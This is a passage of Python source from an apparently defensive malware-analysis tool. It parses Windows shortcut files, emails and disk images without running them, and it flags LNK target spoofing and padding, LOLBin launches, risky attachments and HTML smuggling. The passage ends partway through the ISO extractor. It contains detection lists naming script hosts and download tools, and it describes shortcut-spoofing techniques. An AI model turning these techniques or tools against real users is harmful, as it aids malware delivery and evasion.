# =============================================================================
# DOCUMENTS  (containers: LNK, EML, MSG, ISO/IMG, ZIP, 7z, RAR, GZip)
# =============================================================================
# Every member becomes a Child with source "archive member <name>".  LIMITS
# (members, total bytes, compression ratio, nesting) are enforced and limit
# hits are recorded as layer notes.  Nothing here runs sample content.

import email
import email.policy
import email.utils
import tarfile

_CTR_MAX_RATIO = 200                 # uncompressed / compressed per member
_CTR_RATIO_MIN_BYTES = 1024 * 1024   # ratio guard only above this size
_CTR_LNK_CLSID = bytes.fromhex("0114020000000000C000000000000046")
_CTR_LOLBINS = ("powershell", "pwsh", "cmd", "mshta", "wscript", "cscript", "rundll32", "regsvr32",
                "msiexec", "certutil", "bitsadmin", "curl", "conhost", "forfiles", "schtasks",
                "explorer", "msbuild", "installutil", "regasm", "wmic", "hh", "cmstp", "odbcconf")
_CTR_RISKY_EXT = (".exe", ".dll", ".scr", ".com", ".pif", ".cpl", ".js", ".jse", ".vbs", ".vbe", ".wsf",
                  ".hta", ".lnk", ".bat", ".cmd", ".ps1", ".chm", ".msi", ".jar", ".iso", ".img", ".vhd",
                  ".vhdx", ".zip", ".rar", ".7z", ".gz", ".one", ".docm", ".xlsm", ".pptm", ".html", ".htm",
                  ".svg", ".url", ".reg", ".xll", ".xlam")


def _ctr_nesting(ctx: AnalysisContext, layer: Layer) -> int:
    try:
        n = int(layer.meta.get("container_nesting", 0) or 0)
    except (TypeError, ValueError):
        n = 0
    return max(n, int(getattr(ctx, "nesting", 0) or 0))


def _ctr_guard(ctx: AnalysisContext, layer: Layer) -> bool:
    """False (with a note) when the container nesting limit is reached."""
    if _ctr_nesting(ctx, layer) >= LIMITS["max_nesting"]:
        msg = f"nesting limit ({LIMITS['max_nesting']}) reached: container not unpacked"
        layer.notes.append(msg)
        ctx.audit_event("containers", "limit", msg)
        return False
    return True


class _CtrBudget:
    """Per-container member / byte accounting with notes on limit hits."""

    def __init__(self, ctx: AnalysisContext, layer: Layer) -> None:
        self.ctx, self.layer = ctx, layer
        self.members = 0
        self.stopped = False

    def note(self, msg: str) -> None:
        if msg not in self.layer.notes:
            self.layer.notes.append(msg)
            self.ctx.audit_event("containers", "limit", msg)

    def admit(self, name: str, size: int) -> bool:
        """Check limits before extracting a member of ``size`` bytes."""
        if self.stopped:
            return False
        cap = min(LIMITS["max_archive_members"], LIMITS["max_children_per_layer"])
        if self.members >= cap:
            self.note(f"member limit ({cap}) reached; remaining members skipped")
            self.stopped = True
            return False
        if size > LIMITS["max_layer_bytes"]:
            self.note(f"member {name} skipped: {size} bytes exceeds the per-member limit")
            return False
        try:
            self.ctx.check_extract_budget(size)
        except LimitExceeded:
            self.note("total extracted bytes limit reached; remaining members skipped")
            self.stopped = True
            return False
        self.members += 1
        return True


def _ctr_child(ctx: AnalysisContext, layer: Layer, data: bytes, name: str, technique: str,
               engine_id: str, source: str | None = None, note: str = "") -> Child:
    """Child for an archive member (records the embedded table entry)."""
    ctx.document.setdefault("embedded", []).append({
        "name": name, "type": _doc_magic_type(data, name) if "_doc_magic_type" in globals() else "",
        "size": len(data), "sha256": sha256_hex(data), "source": source or f"archive member {name}",
        "layer_id": None})
    low = name.lower()
    pe = len(data) > 0x40 and data[:2] == b"MZ"
    if pe or os.path.splitext(low)[1] in _CTR_RISKY_EXT[:21]:
        ctx.add_finding("archive_risky_member", "Container delivers an executable / script file", "medium", 20,
                        f"{name} ({len(data)} bytes)", ["T1204.002", "T1566.001"], layer.label(), "delivery")
    return Child(data=data, technique=technique, engine=engine_id, name=name,
                 source=source or f"archive member {name}", is_payload=pe and b"PE\x00\x00" in data[:1024],
                 note=note, meta={"container_nesting": _ctr_nesting(ctx, layer) + 1})


def _ctr_passwords(ctx: AnalysisContext) -> list[str | None]:
    out: list[str | None] = []
    for p in (ctx.options.zip_password, ZIP_PASSWORD, "", None):
        if p not in out:
            out.append(p)
    return out


def _ctr_struct(ctx: AnalysisContext, path: str, type_: str, size: int, note: str = "") -> None:
    lst = ctx.document.setdefault("structure", [])
    if len(lst) < 5000:
        lst.append({"path": path, "type": type_, "size": int(size), "note": note})


# --- LNK (MS-SHLLINK) ---------------------------------------------------------------

_CTR_LNK_FLAGS = ["HasLinkTargetIDList", "HasLinkInfo", "HasName", "HasRelativePath", "HasWorkingDir",
                  "HasArguments", "HasIconLocation", "IsUnicode", "ForceNoLinkInfo", "HasExpString",
                  "RunInSeparateProcess", "Unused1", "HasDarwinID", "RunAsUser", "HasExpIcon",
                  "NoPidlAlias", "Unused2", "RunWithShimLayer", "ForceNoLinkTrack",
                  "EnableTargetMetadata", "DisableLinkPathTracking", "DisableKnownFolderTracking",
                  "DisableKnownFolderAlias", "AllowLinkToLink", "UnaliasOnSave",
                  "PreferEnvironmentPath", "KeepLocalIDListForUNCTarget"]
_CTR_SHOW = {1: "SW_SHOWNORMAL", 3: "SW_SHOWMAXIMIZED", 7: "SW_SHOWMINNOACTIVE"}
_CTR_KNOWN_GUIDS = {"20D04FE0-3AEA-1069-A2D8-08002B30309D": "My Computer",
                    "59031A47-3F72-44A7-89C5-5595FE6B30EE": "%USERPROFILE%",
                    "450D8FBA-AD25-11D0-98A8-0800361B1103": "My Documents",
                    "208D2C60-3AEA-1069-A2D7-08002B30309D": "Network"}


def _ctr_guid(b: bytes) -> str:
    return str(uuid.UUID(bytes_le=bytes(b[:16]))).upper()


def _ctr_filetime(v: int) -> str | None:
    if not v:
        return None
    with contextlib.suppress(OverflowError, OSError, ValueError):
        t = _dt.datetime(1601, 1, 1, tzinfo=_dt.timezone.utc) + _dt.timedelta(microseconds=v // 10)
        return t.replace(microsecond=0).isoformat()
    return None


def _ctr_cstr(b: bytes, off: int, unicode: bool = False) -> str:
    if off <= 0 or off >= len(b):
        return ""
    if unicode:
        end = off
        while end + 1 < len(b) and b[end:end + 2] != b"\x00\x00":
            end += 2
        return b[off:end].decode("utf-16-le", "replace")
    end = b.find(b"\x00", off)
    return b[off: end if end >= 0 else len(b)].decode("cp1252", "replace")


def _ctr_shell_items(idl: bytes) -> str:
    """Best-effort path from a LinkTargetIDList."""
    parts: list[str] = []
    pos = 0
    while pos + 2 <= len(idl):
        size = struct.unpack_from("<H", idl, pos)[0]
        if size < 2:
            break
        item = idl[pos + 2: pos + size]
        pos += size
        if not item:
            continue
        t = item[0]
        if t == 0x1F and len(item) >= 18:
            g = _ctr_guid(item[2:18])
            if g in ("59031A47-3F72-44A7-89C5-5595FE6B30EE",):
                parts.append(_CTR_KNOWN_GUIDS[g])
        elif 0x20 <= t <= 0x2F and len(item) > 3:
            drive = item[1:].split(b"\x00", 1)[0].decode("cp1252", "replace")
            if re.match(r"^[A-Za-z]:\\?$", drive):
                parts = [drive.rstrip("\\")]
        elif 0x30 <= t <= 0x3F and len(item) > 13:
            short = item[12:].split(b"\x00", 1)[0].decode("cp1252", "replace")
            long_name = ""
            ext = item.find(b"\x04\x00\xef\xbe")
            if ext > 0:
                tail = item[ext + 4:]
                best = ""
                for m in re.finditer(rb"((?:[\x20-\x7e]\x00){2,})\x00\x00", tail):
                    s = m.group(1).decode("utf-16-le", "replace")
                    if len(s) > len(best):
                        best = s
                long_name = best
            parts.append(long_name or short)
    if not parts:
        return ""
    return parts[0] + ("\\" if parts[0].endswith(":") else "") + "\\".join(p for p in parts[1:] if p)


def lnk_parse(data: bytes) -> dict:
    """Parse a Windows shortcut (MS-SHLLINK) into a dict (pure Python, no side effects)."""
    if len(data) < 0x4C or data[:4] != b"\x4c\x00\x00\x00" or data[4:20] != _CTR_LNK_CLSID:
        raise ValueError("not a Shell Link file")
    flags, attrs, ctime, atime, wtime, fsize, icon_idx, show, hotkey = struct.unpack_from("<IIQQQIiIH", data, 0x14)
    info: dict[str, Any] = {
        "flags": [n for i, n in enumerate(_CTR_LNK_FLAGS) if flags & (1 << i)],
        "file_attributes": attrs, "created": _ctr_filetime(ctime), "accessed": _ctr_filetime(atime),
        "modified": _ctr_filetime(wtime), "target_size": fsize, "icon_index": icon_idx,
        "show_command": _CTR_SHOW.get(show, str(show)), "hotkey": hotkey,
        "idlist_path": "", "local_path": "", "network_path": "", "volume_label": "", "drive_serial": "",
        "drive_type": None, "name": "", "relative_path": "", "working_dir": "", "arguments": "",
        "icon_location": "", "env_target": "", "icon_env": "", "machine_id": "", "darwin_id": "",
        "known_folder": "", "extra_blocks": [], "end_offset": 0}
    uni = bool(flags & 0x80)
    pos = 0x4C
    if flags & 0x1:
        n = struct.unpack_from("<H", data, pos)[0]
        info["idlist_path"] = _ctr_shell_items(data[pos + 2: pos + 2 + n])
        pos += 2 + n
    if flags & 0x2 and not flags & 0x100 and pos + 28 <= len(data):
        li = data[pos:]
        li_size, hdr_size, li_flags, vol_off, lbp_off, cnr_off, cps_off = struct.unpack_from("<7I", li, 0)
        li = li[:li_size]
        lbp_u = cps_u = 0
        if hdr_size >= 0x24 and len(li) >= 0x24:
            lbp_u, cps_u = struct.unpack_from("<II", li, 0x1C)
        if li_flags & 1:
            if vol_off and vol_off + 16 <= len(li):
                vsize, dtype, serial, lab_off = struct.unpack_from("<IIII", li, vol_off)
                info["drive_type"] = dtype
                info["drive_serial"] = f"{serial:08X}"
                if lab_off == 0x14 and vol_off + 0x14 <= len(li):
                    lab_u = struct.unpack_from("<I", li, vol_off + 0x10)[0]
                    info["volume_label"] = _ctr_cstr(li, vol_off + lab_u, True)
                else:
                    info["volume_label"] = _ctr_cstr(li, vol_off + lab_off)
            base = _ctr_cstr(li, lbp_u, True) if lbp_u else _ctr_cstr(li, lbp_off)
            suffix = _ctr_cstr(li, cps_u, True) if cps_u else _ctr_cstr(li, cps_off)
            info["local_path"] = base + suffix
        if li_flags & 2 and cnr_off and cnr_off + 20 <= len(li):
            _sz, _fl, net_off, _dev_off, _prov = struct.unpack_from("<5I", li, cnr_off)
            net = _ctr_cstr(li, cnr_off + net_off)
            if net_off > 0x14 and cnr_off + 0x1C <= len(li):
                nu = struct.unpack_from("<I", li, cnr_off + 0x14)[0]
                net = _ctr_cstr(li, cnr_off + nu, True) or net
            suffix = _ctr_cstr(li, cps_u, True) if cps_u else _ctr_cstr(li, cps_off)
            info["network_path"] = net + ("\\" + suffix if suffix else "")
        pos += li_size
    for bit, key in ((0x4, "name"), (0x8, "relative_path"), (0x10, "working_dir"),
                     (0x20, "arguments"), (0x40, "icon_location")):
        if flags & bit and pos + 2 <= len(data):
            cnt = struct.unpack_from("<H", data, pos)[0]
            pos += 2
            nbytes = cnt * (2 if uni else 1)
            raw = data[pos: pos + nbytes]
            info[key] = raw.decode("utf-16-le" if uni else "cp1252", "replace")
            pos += nbytes
    blocks = 0
    while pos + 4 <= len(data) and blocks < 64:
        bsize = struct.unpack_from("<I", data, pos)[0]
        if bsize < 4:
            pos += 4
            break
        if bsize < 8 or pos + bsize > len(data):
            break
        sig = struct.unpack_from("<I", data, pos + 4)[0]
        blk = data[pos: pos + bsize]
        blocks += 1
        info["extra_blocks"].append(f"0x{sig:08X}")
        if sig in (0xA0000001, 0xA0000007, 0xA0000006) and len(blk) >= 8 + 260 + 520:
            ansi = blk[8:268].split(b"\x00", 1)[0].decode("cp1252", "replace")
            wide = blk[268:788].decode("utf-16-le", "replace").split("\x00", 1)[0]
            key = {0xA0000001: "env_target", 0xA0000007: "icon_env", 0xA0000006: "darwin_id"}[sig]
            info[key] = wide or ansi
            if sig == 0xA0000001:
                info["env_present"] = True
                info["env_ansi"] = ansi
                info["env_unicode"] = wide
                info["env_null"] = not blk[8:788].strip(b"\x00")
        elif sig == 0xA0000003 and len(blk) >= 0x60:
            info["machine_id"] = blk[16:32].split(b"\x00", 1)[0].decode("cp1252", "replace")
        elif sig == 0xA000000B and len(blk) >= 28:
            info["known_folder"] = _ctr_guid(blk[8:24])
        pos += bsize
    info["end_offset"] = min(pos, len(data))
    return info


def _ctr_lnk_target(info: dict) -> str:
    return (info.get("local_path") or info.get("network_path") or info.get("env_target")
            or info.get("idlist_path") or info.get("relative_path") or "")


# LNK spoofing and padding analysis (research item 21).  Sources: Trend Micro ZDI
# ZDI-CAN-25373 (Mar 2025, later CVE-2025-9491) and Logpoint's write-up: command
# lines padded with SP/HT/LF/VT/FF/CR hide the arguments past the 260-character
# Properties view.  W. Beukema (reported by CSO Online, 13 Feb 2026) described four
# padding-free spoofs: an invalid EnvironmentVariableDataBlock path is displayed
# while the IDList target runs; an env-block/IDList mismatch falls back to
# LinkInfo; an ANSI-only env target with an empty Unicode field; HasExpString with a
# null-filled env block hides the arguments.  The behaviour is modelled from those
# descriptions (Beukema's own post was not reviewed).
_CTR_PAD_RE = re.compile(r"[ \t\n\x0b\x0c\r]{50,}")
_CTR_WS_RE = re.compile(r"[ \t\n\x0b\x0c\r]+")


def _ctr_path_valid(p: str) -> bool:
    """Syntactically valid Windows target path (drive, UNC or %VAR% prefix)."""
    p = (p or "").strip()
    if not p or re.search(r'[<>|"*?\x00-\x1f]', p):
        return False
    return bool(re.match(r"(?i)^(%[a-z_][\w()]*%|[a-z]:\\|\\\\[^\\]+\\)", p))


def _ctr_same_path(a: str, b: str) -> bool:
    """Loose comparison: case-insensitive; a %VAR% prefix matches any expansion."""
    na, nb = (x.strip().lower().replace("/", "\\") for x in (a, b))
    if not na or not nb:
        return True
    if na == nb:
        return True
    for x, y in ((na, nb), (nb, na)):
        m = re.match(r"^%[^%]+%(\\.*)$", x)
        if m and y.endswith(m.group(1)):
            return True
    return False


def lnk_spoof_analysis(info: dict, size: int) -> dict:
    """Displayed vs executed target / arguments of a parsed LNK, plus anomalies.

    ``anomalies`` items: {"id": a..e, "title", "detail"}.
    """
    idl, li = info.get("idlist_path", ""), info.get("local_path") or info.get("network_path", "")
    env_present = bool(info.get("env_present"))
    env_a, env_u = info.get("env_ansi", ""), info.get("env_unicode", "")
    env = env_u or env_a
    args = info.get("arguments", "")
    anomalies: list[dict] = []
    if env_present and env and not info.get("env_null"):
        displayed = env
        if not _ctr_path_valid(env):
            executed = idl or li or env
            if executed != env:
                anomalies.append({"id": "b", "title": "invalid environment-block path is displayed; the IDList target runs",
                                  "detail": f"shown {env!r}, runs {executed!r}"})
        elif idl and not _ctr_same_path(env, idl):
            executed = li or idl
            anomalies.append({"id": "b", "title": "environment-block and IDList targets disagree; LinkInfo target runs",
                              "detail": f"env {env!r}, IDList {idl!r}, LinkInfo {li!r}"})
        else:
            executed = env
    else:
        displayed = idl or li or info.get("relative_path", "")
        executed = idl or li or info.get("relative_path", "")
        if idl and li and not _ctr_same_path(idl, li):
            anomalies.append({"id": "b", "title": "IDList and LinkInfo targets disagree",
                              "detail": f"IDList {idl!r}, LinkInfo {li!r}"})
    if env_present and env_a and not env_u:
        anomalies.append({"id": "c", "title": "ANSI-only environment target (empty Unicode field)",
                          "detail": env_a})
    displayed_args = args[:260]
    if "HasExpString" in info.get("flags", []) and env_present and info.get("env_null") and args:
        displayed_args = ""
        anomalies.append({"id": "d", "title": "HasExpString with a null-filled environment block hides the arguments",
                          "detail": f"{len(args)} hidden argument characters"})
    if args and (_CTR_PAD_RE.search(args) or len(args) > 260):
        m = _CTR_PAD_RE.search(args)
        anomalies.append({"id": "a", "title": "whitespace-padded / over-long arguments (ZDI-CAN-25373 / CVE-2025-9491)",
                          "detail": f"{len(args)} chars" + (f", padding run of {len(m.group(0))}" if m else "")})
        if m and m.start() < 260:
            displayed_args = args[: m.start()]
    if size > 1024 * 1024:
        anomalies.append({"id": "e", "title": "unusually large LNK file", "detail": f"{size} bytes"})
    return {"displayed_target": displayed, "executed_target": executed,
            "displayed_arguments": displayed_args, "executed_arguments": args,
            "stripped_command_line": _CTR_WS_RE.sub(" ", f"{executed} {args}").strip(),
            "sources": {"idlist": idl, "linkinfo": li, "env_ansi": env_a, "env_unicode": env_u},
            "anomalies": anomalies}


def _ctr_extract_lnk(ctx: AnalysisContext, layer: Layer) -> list[Child]:
    data = layer.data
    try:
        info = lnk_parse(data)
    except (ValueError, struct.error) as exc:
        layer.notes.append(f"LNK parse failed: {exc}")
        return []
    src = layer.label()
    spoof = lnk_spoof_analysis(info, len(data))
    target = spoof["executed_target"] or _ctr_lnk_target(info)
    args = info.get("arguments", "")
    ctx.document["lnk"] = spoof
    md = ctx.document.setdefault("metadata", {})
    md.setdefault("format", "Windows shortcut (LNK)")
    for k in ("created", "modified", "accessed", "working_dir", "icon_location", "machine_id",
              "drive_serial", "volume_label", "show_command", "name", "relative_path"):
        if info.get(k):
            md.setdefault(f"lnk_{k}", str(info[k])[:500])
    md.setdefault("lnk_target", target)
    md.setdefault("lnk_arguments", args[:4000])
    md.setdefault("lnk_displayed_target", spoof["displayed_target"])
    md.setdefault("lnk_executed_target", spoof["executed_target"])
    md.setdefault("lnk_displayed_arguments", spoof["displayed_arguments"][:4000])
    _ctr_struct(ctx, "ShellLinkHeader", "lnk_header", 0x4C, ", ".join(info["flags"]))
    for k, v in spoof["sources"].items():
        if v:
            _ctr_struct(ctx, f"target source: {k}", "lnk_target", len(v), v[:300])
    if info["extra_blocks"]:
        _ctr_struct(ctx, "ExtraData", "lnk_extra", 0, ", ".join(info["extra_blocks"]))
    for an in spoof["anomalies"]:
        layer.notes.append(f"LNK anomaly ({an['id']}): {an['title']}: {an['detail']}"[:400])
    ids = {an["id"] for an in spoof["anomalies"]}
    if "a" in ids:
        ctx.add_finding("lnk_padded_args", "Shortcut hides arguments with whitespace padding (CVE-2025-9491)",
                        "high", 35, next(a["detail"] for a in spoof["anomalies"] if a["id"] == "a"),
                        ["T1027", "T1204.002"], src, "evasion")
    if ids & {"b", "c", "d"}:
        ctx.add_finding("lnk_target_spoof", "Shortcut shows a different target / arguments than it runs",
                        "high", 40, f"displayed {spoof['displayed_target']!r} / args {spoof['displayed_arguments'][:60]!r}; "
                        f"executes {spoof['executed_target']!r} / args {args[:120]!r}"[:500],
                        ["T1036", "T1204.002"], src, "evasion")
    if "e" in ids:
        ctx.add_finding("lnk_oversized", "Oversized shortcut file (> 1 MB)", "medium", 15,
                        f"{len(data)} bytes", ["T1027"], src, "evasion")
    children: list[Child] = []
    base = re.split(r"[\\/]", target)[-1].lower() if target else ""
    stem = base.rsplit(".", 1)[0]
    cmdline = spoof["stripped_command_line"]
    low = cmdline.lower()
    lol = stem if stem in _CTR_LOLBINS else next((x for x in _CTR_LOLBINS if re.search(rf"\b{x}(\.exe)?\b", low)), "")
    if lol:
        ctx.add_ioc("lolbin", f"{lol}.exe", f"LNK target in {src}")
        ctx.add_finding("lnk_lolbin", "Shortcut launches a script host / LOLBin", "high", 35,
                        f"{base or lol}: {cmdline[:200]}", ["T1204.002", "T1059"], src, "behaviour")
    if info.get("show_command") == "SW_SHOWMINNOACTIVE":
        ctx.add_finding("lnk_hidden_window", "Shortcut starts its target minimised (hidden window)", "medium",
                        15, "", ["T1564.003"], src, "evasion")
    icon = (info.get("icon_location") or info.get("icon_env") or "").lower()
    if icon and re.search(r"\.(pdf|docx?|xlsx?|txt|jpg|png)$|shell32\.dll|imageres\.dll", icon) and lol:
        ctx.add_finding("lnk_icon_disguise", "Shortcut disguises itself with a document icon", "medium", 10,
                        icon[:200], ["T1036"], src, "evasion")
    for text in (args, target, info.get("working_dir", ""), info.get("network_path", "")):
        if text and "_doc_add_url_iocs" in globals():
            _doc_add_url_iocs(ctx, text, f"LNK {src}")
    if info.get("network_path"):
        ctx.add_ioc("path", info["network_path"], f"LNK network target in {src}")
    if args.strip():
        lang = None
        body = cmdline
        if stem in ("powershell", "pwsh") or "powershell" in low or "pwsh" in low:
            lang = "powershell"
            if stem not in ("powershell", "pwsh"):
                m = re.search(r"(?i)(powershell|pwsh)(\.exe)?\b.*", cmdline, re.S)
                body = m.group(0) if m else cmdline
        elif stem == "cmd":
            lang = "batch"
        elif stem == "mshta":
            lang = "hta"
            body = _CTR_WS_RE.sub(" ", args).strip()
        children.append(Child(data=body.encode("utf-8", "replace"), technique="LNK command-line extraction",
                              engine="lnk-parser", kind="script" if lang else None, lang=lang,
                              name="LNK arguments", source=f"LNK arguments in {src}",
                              note="whitespace-stripped executed command line",
                              meta={"container_nesting": _ctr_nesting(ctx, layer)}))
        if lang:
            ctx.add_finding("lnk_embedded_script", "Shortcut with an embedded script command line", "high", 30,
                            cmdline[:200], ["T1204.002", "T1059.001" if lang == "powershell" else "T1059.003"],
                            src, "delivery")
    end = info.get("end_offset", len(data))
    tail = data[end:]
    if len(tail) >= 16 and tail.strip(b"\x00"):
        children.append(_ctr_child(ctx, layer, tail, "lnk_appended_data.bin", "LNK appended data",
                                   "lnk-parser", f"data appended after the LNK structure at 0x{end:X}"))
        ctx.add_finding("lnk_appended", "Data appended after the shortcut structure", "high", 25,
                        f"{len(tail)} bytes at offset 0x{end:X}", ["T1027.009"], src, "obfuscation")
    return children


# --- EML / MSG ----------------------------------------------------------------------

_CTR_IP_RE = re.compile(r"(?<![\d.])((?:25[0-5]|2[0-4]\d|1?\d?\d)(?:\.(?:25[0-5]|2[0-4]\d|1?\d?\d)){3})(?![\d.])")
_CTR_A_RE = re.compile(r"(?is)<a\b[^>]{0,2000}?href\s*=\s*([\"'])(.{0,8192}?)\1[^>]{0,2000}>(.{0,8192}?)</a\s*>")


def _ctr_addr_domain(addr: str) -> str:
    _n, a = email.utils.parseaddr(addr or "")
    return a.rsplit("@", 1)[-1].lower() if "@" in a else ""


def _ctr_mail_headers(ctx: AnalysisContext, headers: dict[str, list[str]], src: str) -> None:
    md = ctx.document.setdefault("metadata", {})
    for k in ("subject", "from", "to", "date", "reply-to", "return-path", "message-id", "x-mailer"):
        if headers.get(k):
            md.setdefault(k.replace("-", "_"), headers[k][0][:500])
    for k in ("from", "reply-to", "return-path", "sender"):
        for v in headers.get(k, []):
            for _n, a in email.utils.getaddresses([v]):
                if "@" in a:
                    ctx.add_ioc("email", a, f"email {k} header")
    for v in headers.get("received", []) + headers.get("x-originating-ip", []) + headers.get("x-sender-ip", []):
        for ip in _CTR_IP_RE.findall(v):
            with contextlib.suppress(ValueError):
                ipa = ipaddress.ip_address(ip)
                internal = ipa.is_loopback or ipa.is_link_local or ipa.is_unspecified or any(
                    ipa in ipaddress.ip_network(n) for n in ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16"))
                if not internal:
                    ctx.add_ioc("ip", ip, "email Received header")
    fd = _ctr_addr_domain((headers.get("from") or [""])[0])
    rd = _ctr_addr_domain((headers.get("reply-to") or [""])[0])
    if fd and rd and fd != rd:
        ctx.add_finding("email_replyto_mismatch", "Reply-To domain differs from the From domain", "medium", 15,
                        f"From {fd}, Reply-To {rd}", ["T1566"], src, "phishing")


def _ctr_mail_bodies(ctx: AnalysisContext, layer: Layer, plain: str, htmls: list[str], src: str) -> list[Child]:
    children: list[Child] = []
    if "_doc_add_url_iocs" in globals():
        _doc_add_url_iocs(ctx, plain, "email body (text)")
    for h in htmls:
        for m in _CTR_A_RE.finditer(h[: LIMITS["max_regex_input"]]):
            target = html.unescape(m.group(2)).strip()
            disp = html.unescape(re.sub(r"(?s)<[^>]+>", "", m.group(3))).strip()
            if "_doc_add_link" in globals() and target:
                link = _doc_add_link(ctx, disp, target, "hyperlink", "email body (HTML)")
                if link["mismatch"]:
                    ctx.add_finding("doc_link_mismatch", "Hyperlink text does not match its real target",
                                    "medium", 25, f"shows '{disp[:80]}' but opens {defang(target[:200], 'url')}",
                                    ["T1566.002"], "email body (HTML)", "phishing")
            if target:
                if re.match(r"(?i)^(https?|ftp)://", target):
                    ctx.add_ioc("url", target, "hyperlink in email body (HTML)")
        if "_doc_add_url_iocs" in globals():
            _doc_add_url_iocs(ctx, html.unescape(h), "email body (HTML)")
        if re.search(r"(?i)<script\b|atob\s*\(|msSaveOrOpenBlob|\.download\s*=", h):
            ctx.add_finding("email_html_smuggling", "HTML body with script (possible HTML smuggling)", "high", 30,
                            "", ["T1027.006", "T1566.001"], src, "delivery")
            children.append(Child(data=h.encode("utf-8", "replace"), technique="Email HTML body",
                                  engine="email", name="body.html", source="email body (HTML)",
                                  meta={"container_nesting": _ctr_nesting(ctx, layer) + 1}))
    return children


def _ctr_attachment_finding(ctx: AnalysisContext, name: str, src: str) -> None:
    if os.path.splitext(name.lower())[1] in _CTR_RISKY_EXT:
        ctx.add_finding("email_risky_attachment", "Email carries a risky attachment", "high", 30, name[:200],
                        ["T1566.001", "T1204.002"], src, "delivery")


def _ctr_extract_eml(ctx: AnalysisContext, layer: Layer) -> list[Child]:
    try:
        msg = email.message_from_bytes(layer.data, policy=email.policy.default)
    except Exception as exc:  # noqa: BLE001
        layer.notes.append(f"email parse failed: {exc}")
        return []
    src = layer.label()
    ctx.document.setdefault("metadata", {}).setdefault("format", "Email (RFC 822)")
    headers: dict[str, list[str]] = {}
    for k, v in msg.items():
        headers.setdefault(k.lower(), []).append(str(v))
    _ctr_mail_headers(ctx, headers, src)
    budget = _CtrBudget(ctx, layer)
    children: list[Child] = []
    plain_parts: list[str] = []
    htmls: list[str] = []
    for i, part in enumerate(msg.walk()):
        if i > 2000:
            budget.note("MIME part limit reached")
            break
        ctype = part.get_content_type()
        _ctr_struct(ctx, f"part {i}", ctype, len(part.as_bytes()) if not part.is_multipart() else 0,
                    part.get_filename() or "")
        if part.is_multipart():
            continue
        fname = part.get_filename()
        disp = part.get_content_disposition()
        if ctype == "message/rfc822":
            blob = part.as_bytes()
            inner = part.get_payload()
            if isinstance(inner, list) and inner:
                blob = inner[0].as_bytes()
            if budget.admit("attached message", len(blob)):
                children.append(_ctr_child(ctx, layer, blob, fname or "attached.eml", "Email attachment",
                                           "email", f"email attachment {fname or 'attached.eml'}"))
            continue
        if fname or disp == "attachment" or (disp == "inline" and not ctype.startswith("text/")):
            try:
                payload = part.get_payload(decode=True) or b""
            except Exception:  # noqa: BLE001
                payload = b""
            name = fname or f"attachment_{i}"
            _ctr_attachment_finding(ctx, name, src)
            if budget.admit(name, len(payload)):
                children.append(_ctr_child(ctx, layer, payload, name, "Email attachment extraction", "email",
                                           f"email attachment {name}"))
            continue
        if ctype in ("text/plain", "text/html"):
            try:
                text = part.get_content()
            except Exception:  # noqa: BLE001
                text = (part.get_payload(decode=True) or b"").decode("utf-8", "replace")
            (htmls if ctype == "text/html" else plain_parts).append(str(text)[:4 * 1024 * 1024])
    children += _ctr_mail_bodies(ctx, layer, "\n".join(plain_parts), htmls, src)
    return children


@provide("documents_msg_extract")
def documents_msg_extract(ctx: AnalysisContext, layer: Layer) -> list[Child]:
    """Analyse ``layer`` as an Outlook .msg (extract-msg)."""
    xm = optional_import("extract_msg")
    if xm is None:
        layer.notes.append("extract-msg unavailable: MSG not parsed")
        return []
    try:
        with contextlib.redirect_stderr(io.StringIO()):
            msg = xm.openMsg(layer.data, strict=False, delayAttachments=False)
    except Exception as exc:  # noqa: BLE001
        layer.notes.append(f"MSG parse failed: {type(exc).__name__}: {exc}")
        return []
    src = layer.label()
    children: list[Child] = []
    try:
        ctx.document.setdefault("metadata", {}).setdefault("format", "Outlook MSG")
        headers: dict[str, list[str]] = {}
        with contextlib.suppress(Exception):
            hdr = msg.header
            if hdr is not None:
                for k, v in hdr.items():
                    headers.setdefault(k.lower(), []).append(str(v))
        for key, attr in (("subject", "subject"), ("from", "sender"), ("to", "to"), ("date", "date")):
            with contextlib.suppress(Exception):
                val = getattr(msg, attr)
                if val and key not in headers:
                    headers[key] = [str(val)]
        _ctr_mail_headers(ctx, headers, src)
        plain = ""
        htmls: list[str] = []
        with contextlib.suppress(Exception):
            plain = str(msg.body or "")
        with contextlib.suppress(Exception):
            hb = msg.htmlBody
            if hb:
                htmls.append(hb.decode("utf-8", "replace") if isinstance(hb, bytes) else str(hb))
        children += _ctr_mail_bodies(ctx, layer, plain, htmls, src)
        budget = _CtrBudget(ctx, layer)
        for i, att in enumerate(list(msg.attachments)[:LIMITS["max_children_per_layer"]]):
            name = ""
            with contextlib.suppress(Exception):
                name = att.longFilename or att.shortFilename or att.getFilename() or ""
            name = name or f"attachment_{i}"
            data = None
            with contextlib.suppress(Exception):
                data = att.data
            if data is not None and not isinstance(data, (bytes, bytearray)):
                with contextlib.suppress(Exception):
                    data = data.exportBytes()
            if not isinstance(data, (bytes, bytearray)):
                continue
            _ctr_struct(ctx, f"attachment {name}", "msg_attachment", len(data))
            _ctr_attachment_finding(ctx, name, src)
            if budget.admit(name, len(data)):
                children.append(_ctr_child(ctx, layer, bytes(data), name, "MSG attachment extraction",
                                           "extract-msg", f"email attachment {name}"))
    finally:
        with contextlib.suppress(Exception):
            msg.close()
    return children


# --- ISO / IMG ---------------------------------------------------------------------

def _ctr_extract_iso(ctx: AnalysisContext, layer: Layer) -> list[Child]:
    children: list[Child] = []
    budget = _CtrBudget(ctx, layer)
    src = layer.label()
    ctx.add_finding("disk_image_delivery", "Disk image container (Mark-of-the-Web bypass delivery)", "medium",
                    15, "", ["T1553.005", "T1566.001"], src, "delivery")
    pycdlib = optional_import("pycdlib")
    if pycdlib is not None:
        iso = pycdlib.PyCdlib()
        try:
            iso.open_fp(io.BytesIO(layer.data))
            if iso.has_udf():
                key = "udf_path"
            elif iso.has_joliet():
                key = "joliet_path"
            elif iso.has_rock_ridge():
                key = "rr_path"
            else:
                key = "iso_path"
            ctx.document.setdefault("metadata", {}).setdefault("format", f"ISO 9660 ({key.split('_')[0]})")
            for dirname, _dirs, files in iso.walk(**{key: "/"}):
                for fn in files:
                    full = dirname.rstrip("/") + "/" + fn
                    shown = re.sub(r";\d+$", "", full).lstrip("/")
                    size = 0
                    with contextlib.suppress(Exception):
                        size = iso.get_record(**{key: full}).get_data_length()
                    _ctr_struct(ctx, shown, "iso_file", size)
                    if not budget.admit(shown, size):
                        if budget.stopped:
                            break
                        continue
                    out = io.BytesIO()
                    try:
                        iso.get_file_from_iso_fp(out, **{key: full})
